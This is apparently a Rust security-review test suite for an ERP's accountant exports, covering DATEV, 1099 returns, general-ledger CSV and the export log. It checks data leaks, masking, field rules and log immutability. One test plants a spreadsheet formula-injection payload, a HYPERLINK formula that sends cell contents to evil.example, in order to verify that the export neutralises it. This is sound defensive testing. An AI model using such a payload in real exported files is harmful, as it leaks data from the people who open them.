//! Review 10: accountant exports (DATEV, information returns, gl.export,
//! export_log). Each test states what should hold; a failing test is a
//! finding.

use crate::common;

use axum::http::StatusCode;
use common::{TestApp, id};
use serde_json::{Value, json};

async fn run(t: &TestApp, command: &str, input: Value) -> Value {
    let (status, body) = t.command(&t.admin, command, input).await;
    assert_eq!(status, StatusCode::OK, "{command}: {body}");
    body
}

async fn account(t: &TestApp, company: &str, code: &str) -> String {
    let (_, list) = t
        .get(
            &t.admin,
            &format!("/api/entities/account?company_id={company}&code={code}"),
        )
        .await;
    list["items"][0]["id"].as_str().unwrap().to_owned()
}

async fn invoice(
    t: &TestApp,
    doc_type: &str,
    company: &str,
    party: (&str, &str),
    date: &str,
    line: Value,
) -> Value {
    let mut body = json!({ "lines": [line] });
    body[party.0] = json!(party.1);
    if doc_type == "vendor_invoice" {
        body["vendor_reference"] = json!(format!("V-{date}-{}", party.1));
    }
    let (status, draft) = t
        .post(
            &t.admin,
            &format!("/api/documents/{doc_type}"),
            json!({ "company_id": company, "doc_date": date, "body": body }),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{draft}");
    run(t, &format!("{doc_type}.post"), json!({ "id": id(&draft) })).await
}

async fn pay(t: &TestApp, company: &str, bank: &Value, invoice: &Value, date: &str) -> Value {
    let item = invoice["postings"][0]["entries"]["open_items"][0]["id"].clone();
    let draft = run(
        t,
        "payment.draft",
        json!({ "company_id": company, "open_item_ids": [item], "bank_account_id": bank,
                "doc_date": date }),
    )
    .await;
    run(t, "payment.post", json!({ "id": draft["id"] })).await
}

async fn journal(
    t: &TestApp,
    company: &str,
    date: &str,
    memo: &str,
    debit: &str,
    credit: &str,
    amount: &str,
) {
    let (status, draft) = t
        .post(
            &t.admin,
            "/api/documents/journal_entry",
            json!({ "company_id": company, "doc_date": date, "memo": memo,
                    "body": { "lines": [
                        { "account_id": debit, "debit": amount },
                        { "account_id": credit, "credit": amount }] } }),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{draft}");
    run(t, "journal_entry.post", json!({ "id": draft["id"] })).await;
}

/// A US company with one 1099 vendor paid $2,500 in 2026.
async fn us_with_1099_vendor(t: &TestApp) -> String {
    let created = run(
        t,
        "company.setup",
        json!({ "template": "us_small_business", "code": "OHIO", "name": "Ohio Widgets",
                "first_year": 2026 }),
    )
    .await;
    let c = created["company"]["id"].as_str().unwrap().to_owned();
    let bank = created["roles"]["bank"]["id"].clone();
    let expense = account(t, &c, "6070").await;
    let v = t
        .create("vendor", json!({ "code": "JANE", "name": "Jane Doe" }))
        .await;
    t.create(
        "vendor_information_return",
        json!({ "vendor_id": v, "form": "us_1099", "box": "nec_1" }),
    )
    .await;
    run(
        t,
        "party.set",
        json!({ "party_type": "vendor", "party_id": v,
                "addresses": [{ "kind": "billing", "is_default": true, "street": "1 Main St",
                                "city": "Columbus", "region": "OH", "postcode": "43004",
                                "country_code": "US" }],
                "tax_ids": [{ "scheme": "us_ssn", "value": "123-45-6789" }] }),
    )
    .await;
    let bill = invoice(
        t,
        "vendor_invoice",
        &c,
        ("vendor_id", &v),
        "2026-02-10",
        json!({ "account_id": expense, "description": "Consulting", "qty": "1",
                "unit_price": "2500.00" }),
    )
    .await;
    pay(t, &c, &bank, &bill, "2026-03-01").await;
    c
}

/// A preview runs the export, returns the whole file and rolls back the
/// export_log row: a file leaves the system with no record that it did.
#[tokio::test]
async fn a_preview_of_an_export_does_not_hand_out_an_unrecorded_file() {
    let t = TestApp::start().await;
    let c = us_with_1099_vendor(&t).await;
    let before = t.count("SELECT count(*) FROM export_log").await;
    let (status, body) = t
        .post(
            &t.admin,
            "/api/commands/information_return.export?preview=true",
            json!({ "company_id": c, "form": "us_1099", "year": 2026 }),
        )
        .await;
    let (gl_status, gl) = t
        .post(
            &t.admin,
            "/api/commands/gl.export?preview=true",
            json!({ "company_id": c, "from": "2026-01-01", "to": "2026-12-31", "format": "csv" }),
        )
        .await;
    let after = t.count("SELECT count(*) FROM export_log").await;
    t.stop().await;
    let leaked = status == StatusCode::OK
        && body["result"]["text"]
            .as_str()
            .is_some_and(|s| s.contains("123-45-6789"));
    let gl_leaked = gl_status == StatusCode::OK && gl["result"]["file"]["text"].is_string();
    assert!(
        !(leaked || gl_leaked) || after > before,
        "a preview handed out the file (1099: {leaked}, gl: {gl_leaked}) and export_log has \
         {after} rows (was {before})"
    );
}

/// information_return.export is an ordinary (not sensitive) action, so the
/// kernel writes its whole output (the CSV with full SSNs, as text and as
/// base64) to outbox_event, from where webhooks send it on.
#[tokio::test]
async fn the_full_tins_of_an_information_return_do_not_reach_the_outbox() {
    let t = TestApp::start().await;
    let c = us_with_1099_vendor(&t).await;
    run(
        &t,
        "information_return.export",
        json!({ "company_id": c, "form": "us_1099", "year": 2026 }),
    )
    .await;
    let in_outbox = t
        .count(
            "SELECT count(*) FROM outbox_event
             WHERE topic = 'information_return.export' AND payload::text LIKE '%123-45-6789%'",
        )
        .await;
    // The whole general ledger CSV goes there too.
    run(
        &t,
        "gl.export",
        json!({ "company_id": c, "from": "2026-01-01", "to": "2026-12-31", "format": "csv" }),
    )
    .await;
    let gl_file = t
        .count(
            "SELECT count(*) FROM outbox_event
             WHERE topic = 'gl.export' AND payload->'output'->'file'->>'data' IS NOT NULL",
        )
        .await;
    t.stop().await;
    assert_eq!(in_outbox, 0, "the outbox holds the vendor's full SSN");
    assert_eq!(gl_file, 0, "the outbox holds the whole general ledger file");
}

/// A memo that starts with `=`, `+`, `-` or `@` is written as is; a
/// spreadsheet opening the CSV runs it as a formula.
#[tokio::test]
async fn the_general_ledger_csv_does_not_carry_formulas() {
    let t = TestApp::start().await;
    let co = t.company("CSV", "USD").await;
    journal(
        &t,
        &co.id,
        "2026-03-15",
        "=1+2",
        &co.cash,
        &co.revenue,
        "10.00",
    )
    .await;
    journal(
        &t,
        &co.id,
        "2026-03-16",
        "=HYPERLINK(\"http://evil.example/?\"&A1,\"click\")",
        &co.cash,
        &co.revenue,
        "10.00",
    )
    .await;
    let out = run(
        &t,
        "gl.export",
        json!({ "company_id": co.id, "from": "2026-01-01", "to": "2026-12-31", "format": "csv" }),
    )
    .await;
    t.stop().await;
    let text = out["file"]["text"].as_str().unwrap().to_owned();
    assert!(
        !text.contains(",=") && !text.contains(",\"="),
        "a cell starts with '=':\n{text}"
    );
}

/// A field rule that withholds `memo` of ledger entries is honoured when a
/// posting's entries are read, but gl.export returns every memo.
#[tokio::test]
async fn gl_export_withholds_what_field_rules_withhold() {
    let t = TestApp::start().await;
    let co = t.company("FLD", "USD").await;
    let (status, draft) = t
        .post(
            &t.admin,
            "/api/documents/journal_entry",
            json!({ "company_id": co.id, "doc_date": "2026-03-15", "memo": "head",
                    "body": { "lines": [
                        { "account_id": co.cash, "debit": "10.00", "memo": "secret line memo" },
                        { "account_id": co.revenue, "credit": "10.00", "memo": "secret line memo" }] } }),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{draft}");
    let posted = run(&t, "journal_entry.post", json!({ "id": draft["id"] })).await;
    let (reader, _) = t
        .user_with_rules(
            "reader@example.com",
            json!(["gl_entry:read", "journal_entry:read", "account:read",
                   { "deny": "gl_entry:read", "fields": ["memo"] }]),
            Some(&co.id),
        )
        .await;
    let (_, doc) = t
        .get(
            &reader,
            &format!("/api/documents/journal_entry/{}", id(&posted)),
        )
        .await;
    let (status, rows) = t
        .command(
            &reader,
            "gl.export",
            json!({ "company_id": co.id, "from": "2026-01-01", "to": "2026-12-31" }),
        )
        .await;
    t.stop().await;
    // The ledger entries of the posting, as the document shows them, leave
    // the memo out (the document's own body is not subject to field rules).
    let gl = &doc["postings"][0]["entries"]["gl"];
    assert!(
        gl.is_array()
            && gl
                .as_array()
                .unwrap()
                .iter()
                .all(|e| e.get("memo").is_none()),
        "the posting's entries withhold the memo (sanity): {gl}"
    );
    assert_eq!(status, StatusCode::OK, "{rows}");
    assert!(
        !rows.to_string().contains("secret line memo"),
        "gl.export returned a withheld field: {rows}"
    );
}

/// A German company: DATEV settings, a customer, a posted invoice.
async fn de_company(t: &TestApp) -> (String, Value) {
    let created = run(
        t,
        "company.setup",
        json!({ "template": "de_skr03", "code": "MUSTER", "name": "Muster GmbH",
                "first_year": 2026 }),
    )
    .await;
    let c = created["company"]["id"].as_str().unwrap().to_owned();
    t.create(
        "datev_settings",
        json!({ "company_id": c, "consultant_number": 1001, "client_number": 456 }),
    )
    .await;
    (c, created)
}

/// A VAT number whose second byte is inside a character (`DÉ…`) makes
/// `&vat[..2]` panic: the Debitoren/Kreditoren file cannot be made at all.
#[tokio::test]
async fn an_unusual_vat_number_does_not_break_the_party_file() {
    let t = TestApp::start().await;
    let (c, _) = de_company(&t).await;
    let kunde = t
        .create("customer", json!({ "code": "K1", "name": "Kunde" }))
        .await;
    let (status, set) = t
        .command(
            &t.admin,
            "party.set",
            json!({ "party_type": "customer", "party_id": kunde,
                    "tax_ids": [{ "scheme": "eu_vat", "value": "DÉ123456789" }] }),
        )
        .await;
    let erloese = account(&t, &c, "8400").await;
    invoice(
        &t,
        "sales_invoice",
        &c,
        ("customer_id", &kunde),
        "2026-03-10",
        json!({ "account_id": erloese, "description": "Beratung", "qty": "1",
                "unit_price": "100.00" }),
    )
    .await;
    let (export, body) = t
        .command(&t.admin, "datev.export_parties", json!({ "company_id": c }))
        .await;
    t.stop().await;
    if status != StatusCode::OK {
        // The VAT number was refused: nothing to show.
        eprintln!("party.set refused the VAT number: {set}");
        return;
    }
    assert_eq!(export, StatusCode::OK, "{body}");
}

/// A journal entry on the receivables control account (1400, a
/// Sammelkonto in DATEV, which is not booked directly) names no party; it
/// is exported on 1400 with no warning.
#[tokio::test]
async fn a_booking_on_a_control_account_without_a_party_is_flagged() {
    let t = TestApp::start().await;
    let (c, created) = de_company(&t).await;
    let forderungen = account(&t, &c, "1400").await;
    let bank = created["roles"]["bank"]["id"].as_str().unwrap().to_owned();
    journal(
        &t,
        &c,
        "2026-03-05",
        "Umbuchung",
        &forderungen,
        &bank,
        "50.00",
    )
    .await;
    let file = run(
        &t,
        "datev.export_postings",
        json!({ "company_id": c, "from": "2026-03-01", "to": "2026-03-31" }),
    )
    .await;
    t.stop().await;
    let text = file["text"].as_str().unwrap();
    let on_1400 = text.split("\r\n").skip(2).any(|l| {
        let f: Vec<&str> = l.split(';').collect();
        f.len() > 7 && (f[6] == "1400" || f[7] == "1400")
    });
    assert!(
        !on_1400 || !file["warnings"].as_array().unwrap().is_empty(),
        "booked on the Sammelkonto 1400 without a warning: {text}"
    );
}

/// A company in a currency of three decimals: gl.export writes every
/// amount with two, so the file does not tie to the ledger.
#[tokio::test]
async fn the_general_ledger_csv_keeps_the_currencys_decimals() {
    let t = TestApp::start().await;
    t.create(
        "currency",
        json!({ "code": "KWD", "name": "Kuwaiti Dinar", "decimals": 3 }),
    )
    .await;
    let co = t.company("KW", "KWD").await;
    journal(
        &t,
        &co.id,
        "2026-03-15",
        "x",
        &co.cash,
        &co.revenue,
        "1.235",
    )
    .await;
    let out = run(
        &t,
        "gl.export",
        json!({ "company_id": co.id, "from": "2026-01-01", "to": "2026-12-31", "format": "csv" }),
    )
    .await;
    t.stop().await;
    let text = out["file"]["text"].as_str().unwrap();
    assert!(
        text.contains(",1.235,"),
        "the amount lost its third decimal:\n{text}"
    );
}

/// export_log is never changed: not through the generic entity API, not
/// in SQL.
#[tokio::test]
async fn the_export_log_cannot_be_written_or_changed() {
    let t = TestApp::start().await;
    let co = t.company("LOG", "USD").await;
    journal(&t, &co.id, "2026-03-15", "x", &co.cash, &co.revenue, "1.00").await;
    run(
        &t,
        "gl.export",
        json!({ "company_id": co.id, "from": "2026-01-01", "to": "2026-12-31", "format": "csv" }),
    )
    .await;
    let (_, list) = t
        .get(
            &t.admin,
            &format!("/api/entities/export_log?company_id={}", co.id),
        )
        .await;
    let log_id = list["items"][0]["id"].as_str().unwrap().to_owned();
    let (create, _) = t
        .post(
            &t.admin,
            "/api/entities/export_log",
            json!({ "company_id": co.id, "kind": "gl", "rows": 0, "filename": "x",
                    "sha256": "0".repeat(64), "created_by": list["items"][0]["created_by"] }),
        )
        .await;
    let (patch, _) = t
        .patch(
            &t.admin,
            &format!("/api/entities/export_log/{log_id}"),
            json!({ "rows": 99 }),
        )
        .await;
    let (delete, _) = t
        .send(
            "DELETE",
            &format!("/api/entities/export_log/{log_id}"),
            Some(&t.admin),
            None,
            &[],
        )
        .await;
    let sql = sqlx::query("UPDATE export_log SET rows = 5")
        .execute(&t.pool)
        .await;
    t.stop().await;
    assert!(!create.is_success(), "created: {create}");
    assert!(!patch.is_success(), "patched: {patch}");
    assert!(!delete.is_success(), "deleted: {delete}");
    assert!(sql.is_err());
}

/// party.get shows a person's tax number whole only to who may change the
/// party or export information returns; to a reader, its last four.
#[tokio::test]
async fn party_get_masks_a_persons_tax_number_from_a_reader() {
    let t = TestApp::start().await;
    let v = t
        .create("vendor", json!({ "code": "JANE", "name": "Jane Doe" }))
        .await;
    run(
        &t,
        "party.set",
        json!({ "party_type": "vendor", "party_id": v,
                "tax_ids": [{ "scheme": "us_ssn", "value": "123-45-6789" }] }),
    )
    .await;
    let (reader, _) = t
        .user_with_rules("reader@example.com", json!(["vendor:read"]), None)
        .await;
    let (status, read) = t
        .command(
            &reader,
            "party.get",
            json!({ "party_type": "vendor", "party_id": v }),
        )
        .await;
    let whole = run(
        &t,
        "party.get",
        json!({ "party_type": "vendor", "party_id": v }),
    )
    .await;
    t.stop().await;
    assert_eq!(status, StatusCode::OK, "{read}");
    assert_eq!(read["tax_ids"][0]["value"], "***6789", "{read}");
    assert_eq!(whole["tax_ids"][0]["value"], "123-45-6789", "{whole}");
}

/// A 1099 is for one calendar year: a range outside it is refused, not
/// filed under the year given.
#[tokio::test]
async fn a_1099_covers_one_calendar_year() {
    let t = TestApp::start().await;
    let c = us_with_1099_vendor(&t).await;
    let (status, body) = t
        .command(
            &t.admin,
            "information_return.report",
            json!({ "company_id": c, "form": "us_1099", "year": 2026,
                    "from": "2025-12-01", "to": "2026-11-30" }),
        )
        .await;
    t.stop().await;
    assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{body}");
}

/// A VAT identifier that is not a country code and a number is refused.
#[tokio::test]
async fn a_vat_identifier_must_look_like_one() {
    let t = TestApp::start().await;
    let kunde = t
        .create("customer", json!({ "code": "K1", "name": "Kunde" }))
        .await;
    let (status, body) = t
        .command(
            &t.admin,
            "party.set",
            json!({ "party_type": "customer", "party_id": kunde,
                    "tax_ids": [{ "scheme": "eu_vat", "value": "DÉ123456789" }] }),
        )
        .await;
    let (ok, _) = t
        .command(
            &t.admin,
            "party.set",
            json!({ "party_type": "customer", "party_id": kunde,
                    "tax_ids": [{ "scheme": "eu_vat", "value": "FR12 345678901" }] }),
        )
        .await;
    t.stop().await;
    assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{body}");
    assert_eq!(ok, StatusCode::OK);
}

/// The batch's name is at most 30 characters: a longer one is refused,
/// and the one made by default fits whole.
#[tokio::test]
async fn the_batch_name_fits_in_thirty_characters() {
    let t = TestApp::start().await;
    let (c, _) = de_company(&t).await;
    let (status, body) = t
        .command(
            &t.admin,
            "datev.export_postings",
            json!({ "company_id": c, "from": "2026-03-01", "to": "2026-03-31",
                    "description": "x".repeat(31) }),
        )
        .await;
    let file = run(
        &t,
        "datev.export_postings",
        json!({ "company_id": c, "from": "2026-03-01", "to": "2026-03-31" }),
    )
    .await;
    t.stop().await;
    assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{body}");
    let head = file["text"].as_str().unwrap().lines().next().unwrap();
    assert!(
        head.contains("\"erpcraft 01.03.2026-31.03.2026\""),
        "{head}"
    );
}
